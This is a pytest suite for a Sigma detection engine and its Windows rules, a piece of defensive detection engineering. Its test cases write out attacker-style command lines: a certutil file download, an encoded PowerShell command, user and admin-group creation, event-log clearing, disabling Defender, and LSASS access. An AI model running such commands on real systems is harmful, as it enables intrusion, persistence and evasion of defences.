import copy
import re
import subprocess
import sys
import uuid
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import sigma_engine as se  # noqa: E402
import windows_scenario as ws  # noqa: E402

RULE_DIR = ROOT / "rules" / "sigma"


def make(detection, category=None):
    return se.Rule(dict(title="t", id=str(uuid.uuid4()), level="low",
                        logsource={"category": category} if category else {"product": "windows"},
                        detection=detection))


def hit(rule, **event):
    return rule.matches(event)


# ---------- field matching ----------

def test_exact_match_is_case_insensitive():
    r = make({"s": {"Image": "C:\\X.EXE"}, "condition": "s"})
    assert hit(r, Image="c:\\x.exe") and not hit(r, Image="c:\\x.exe.bak")


def test_contains_startswith_endswith():
    assert hit(make({"s": {"C|contains": "mid"}, "condition": "s"}), C="a MID b")
    assert hit(make({"s": {"C|startswith": "ab"}, "condition": "s"}), C="ABc")
    assert not hit(make({"s": {"C|startswith": "bc"}, "condition": "s"}), C="abc")
    assert hit(make({"s": {"C|endswith": "bc"}, "condition": "s"}), C="abc")


def test_list_is_or_and_all_modifier_is_and():
    any_rule = make({"s": {"C|contains": ["x", "y"]}, "condition": "s"})
    all_rule = make({"s": {"C|contains|all": ["x", "y"]}, "condition": "s"})
    assert hit(any_rule, C="just x") and not hit(all_rule, C="just x") and hit(all_rule, C="x and y")


def test_wildcards_and_escaped_wildcards():
    r = make({"s": {"C": "net* /add"}, "condition": "s"})
    assert hit(r, C="net user bob /add") and not hit(r, C="net user bob")
    lit = make({"s": {"C": "a\\*b"}, "condition": "s"})
    assert hit(lit, C="a*b") and not hit(lit, C="axb")
    assert hit(make({"s": {"C": "a?c"}, "condition": "s"}), C="abc")


def test_regex_and_cased():
    assert hit(make({"s": {"C|re": r"-e\w+ [A-Za-z0-9+/=]{8,}"}, "condition": "s"}), C="ps -enc AAAABBBBCCCC")
    cased = make({"s": {"I|cased|endswith": "\\A.exe"}, "condition": "s"})
    assert hit(cased, I="x\\A.exe") and not hit(cased, I="x\\a.exe")


def test_null_missing_and_numbers():
    null_rule = make({"s": {"ParentImage": None}, "condition": "s"})
    assert hit(null_rule) and hit(null_rule, ParentImage="") and not hit(null_rule, ParentImage="x")
    assert not hit(make({"s": {"Missing": "x"}, "condition": "s"}), Other="x")
    assert hit(make({"s": {"EventID": 10}, "condition": "s"}), EventID=10)


def test_list_of_maps_is_or_and_map_is_and():
    r = make({"s": [{"A": "1", "B": "2"}, {"C": "3"}], "condition": "s"})
    assert hit(r, A="1", B="2") and hit(r, C="3") and not hit(r, A="1") and not hit(r, B="2")


# ---------- conditions ----------

def run_cond(cond, a=False, b=False, c=False):
    """Selections a,b,c each match one field; set which fields are present."""
    det = {"a": {"A": "x"}, "b": {"B": "x"}, "c": {"C": "x"}, "condition": cond}
    event = {k: "x" for k, on in (("A", a), ("B", b), ("C", c)) if on}
    return make(det).matches(event)


@pytest.mark.parametrize("a,b,c", [(x, y, z) for x in (0, 1) for y in (0, 1) for z in (0, 1)])
def test_condition_precedence_not_over_and_over_or(a, b, c):
    assert run_cond("a or b and not c", a, b, c) == bool(a or (b and not c))
    assert run_cond("(a or b) and not c", a, b, c) == bool((a or b) and not c)


def test_quantifiers():
    assert run_cond("1 of them", b=True) and not run_cond("1 of them")
    assert run_cond("all of them", True, True, True) and not run_cond("all of them", True, True)
    det = {"sel_one": {"A": "x"}, "sel_two": {"B": "x"}, "other": {"C": "x"}, "condition": "all of sel_*"}
    r = make(det)
    assert r.matches({"A": "x", "B": "x"}) and not r.matches({"A": "x", "C": "x"})
    assert make({**det, "condition": "1 of sel_* and not other"}).matches({"A": "x"})


def test_unsupported_constructs_fail_loudly():
    base = {"s": {"A": "x"}}
    bad = [
        {**base, "condition": "s | count() > 5"},
        {**base, "condition": "missing_selection"},
        {**base, "condition": "1 of nothing_*"},
        {**base, "condition": "s and"},
        {**base, "condition": "(s"},
        {"s": {"A|base64": "x"}, "condition": "s"},
        {"s": ["just", "keywords"], "condition": "s"},
        {**base, "condition": ["s"]},
    ]
    for det in bad:
        with pytest.raises(se.UnsupportedRule):
            make(det)
    with pytest.raises(se.UnsupportedRule):
        make({**base, "condition": "s"}, category="not_a_category")
    with pytest.raises(se.UnsupportedRule):
        se.Rule(dict(title="t", logsource={}, detection={"s": {"A": "x"}, "condition": "s"}))


def test_logsource_category_limits_event_ids():
    r = make({"s": {"Image": "x"}, "condition": "s"}, category="process_creation")
    assert r.matches({"EventID": 1, "Image": "x"})
    assert not r.matches({"EventID": 10, "Image": "x"}) and not r.matches({"Image": "x"})


def test_mitre_tag_extraction():
    assert se.mitre_from_tags(["attack.execution", "attack.t1059.001", "attack.t1204", "cve.2024.1"]) == ["T1059.001", "T1204"]


# ---------- the shipped rules ----------

def rule_files():
    return sorted(RULE_DIR.glob("*.yml"))


def test_rules_exist_and_load():
    assert len(rule_files()) >= 10
    assert len(se.load_rules(RULE_DIR)) == len(rule_files())


def test_rule_metadata_is_complete_and_unique():
    rules = se.load_rules(RULE_DIR)
    ids = [r.id for r in rules]
    assert len(set(ids)) == len(ids)
    for r in rules:
        uuid.UUID(str(r.id))
        assert r.level in se.LEVELS and r.mitre, r.title
        for key in ("description", "author", "date", "falsepositives", "status"):
            assert r.data.get(key), f"{r.title}: missing {key}"
        assert re.search(r"attack\.t\d{4}", " ".join(r.tags)), r.title


def test_every_rule_is_valid_sigma_according_to_pysigma():
    collection = pytest.importorskip("sigma.collection")
    for f in rule_files():
        coll = collection.SigmaCollection.from_yaml(f.read_text(), collect_errors=True)
        assert not coll.errors, f"{f.name}: {coll.errors}"
        assert len(coll.rules) == 1 and not coll.rules[0].errors, f"{f.name}: {coll.rules[0].errors}"


# ---------- positives and near-miss negatives, per rule ----------

def proc(image, cmd, parent="C:\\Windows\\System32\\cmd.exe"):
    return dict(EventID=1, Image=image, CommandLine=cmd, ParentImage=parent)


S32 = "C:\\Windows\\System32\\"
CASES = [  # rule title, should-fire event, near-miss that must stay quiet
    ("PowerShell Encoded Command", proc(S32 + "powershell.exe", "powershell -EncodedCommand SQBFAFgA"),
     proc(S32 + "powershell.exe", "powershell -ExecutionPolicy Bypass -File a.ps1")),
    ("Certutil Used To Download A File", proc(S32 + "certutil.exe", "certutil -URLCache -f http://x/a.exe a.exe"),
     proc(S32 + "certutil.exe", "certutil -hashfile a.exe SHA256")),
    ("Scheduled Task Created With schtasks", proc(S32 + "schtasks.exe", "schtasks /Create /tn x /tr y"),
     proc(S32 + "schtasks.exe", "schtasks /query")),
    ("Local User Account Added With net.exe", proc(S32 + "net1.exe", "net1 user bob pw /add"),
     proc(S32 + "net.exe", "net user")),
    ("Account Added To Local Administrators Group", proc(S32 + "net.exe", "net localgroup Administrators bob /add"),
     proc(S32 + "net.exe", "net localgroup Administrators")),
    ("Windows Event Log Cleared With wevtutil", proc(S32 + "wevtutil.exe", "wevtutil clear-log Security"),
     proc(S32 + "wevtutil.exe", "wevtutil qe Security")),
    ("Defender Real-Time Protection Disabled Via PowerShell", proc(S32 + "powershell.exe", "powershell Set-MpPreference -DisableRealtimeMonitoring 1"),
     proc(S32 + "powershell.exe", "powershell Get-MpPreference")),
    ("Office Application Spawns Command Shell", proc(S32 + "cmd.exe", "cmd /c dir", "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"),
     proc("C:\\Windows\\splwow64.exe", "splwow64.exe", "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE")),
    ("Registry Run Key Value Set", dict(EventID=13, TargetObject="HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\x"),
     dict(EventID=13, TargetObject="HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\x")),
    ("Suspicious Process Access To LSASS", dict(EventID=10, SourceImage="C:\\Temp\\a.exe", TargetImage=S32 + "lsass.exe", GrantedAccess="0x1410"),
     dict(EventID=10, SourceImage="C:\\Windows\\System32\\svchost.exe", TargetImage=S32 + "lsass.exe", GrantedAccess="0x1410")),
    ("Windows Admin Share Mapped With net use", proc(S32 + "net.exe", "net use \\\\FS01\\C$ /user:CORP\\bob pw"),
     proc(S32 + "net.exe", "net use Z: \\\\FS01\\share")),
]


def test_every_shipped_rule_has_a_positive_and_negative_case():
    assert {c[0] for c in CASES} == {r.title for r in se.load_rules(RULE_DIR)}


@pytest.mark.parametrize("title,positive,negative", CASES, ids=[c[0][:30] for c in CASES])
def test_rule_fires_on_positive_and_not_on_near_miss(title, positive, negative):
    rule = next(r for r in se.load_rules(RULE_DIR) if r.title == title)
    assert rule.matches(positive)
    assert not rule.matches(negative)


def test_lsass_filters_use_full_paths_so_a_spoofed_name_is_not_trusted():
    rule = next(r for r in se.load_rules(RULE_DIR) if r.title.startswith("Suspicious Process Access To LSASS"))
    spoof = dict(EventID=10, SourceImage="C:\\Users\\Public\\svchost.exe", TargetImage=S32 + "lsass.exe", GrantedAccess="0x1410")
    assert rule.matches(spoof)


def test_engine_does_not_mutate_events():
    events = ws.build_scenario()
    before = copy.deepcopy(events)
    se.evaluate(se.load_rules(RULE_DIR), events)
    assert events == before


def test_cli_prints_alerts(tmp_path):
    path = tmp_path / "ev.jsonl"
    ws.write_jsonl(path)
    out = subprocess.run([sys.executable, str(ROOT / "sigma_engine.py"), str(path), "--rules", str(RULE_DIR)],
                         capture_output=True, text=True, check=True)
    assert "Certutil Used To Download A File" in out.stdout and "alert(s) from" in out.stderr
